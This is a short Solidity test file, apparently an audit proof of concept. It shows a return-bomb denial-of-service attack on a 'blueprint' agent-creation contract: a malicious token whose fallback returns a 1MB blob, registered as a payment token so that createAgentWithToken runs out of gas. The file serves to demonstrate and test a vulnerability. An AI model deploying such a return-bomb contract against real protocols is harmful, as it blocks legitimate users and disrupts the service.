// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L02_r1 {
    uint256 public immutable blobSize;

    constructor(uint256 _blobSize) {
        blobSize = _blobSize;
    }

    fallback() external {
        uint256 s = blobSize;
        assembly {
            mstore(0, 1)
            return(0, s)
        }
    }
}

contract Exploit_9110_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        ReturnBombToken_9110_L02_r1 bomb = new ReturnBombToken_9110_L02_r1(1_000_000);
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);

        bytes32 pid = keccak256("fresh-project-l02");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            address(bomb)
        );

        vm.prank(attacker);
        (bool success,) = address(blueprint).call{gas: 30_000_000}(data);
        assertFalse(success, "1MB return bomb did not OOG at 30M gas");
    }
}
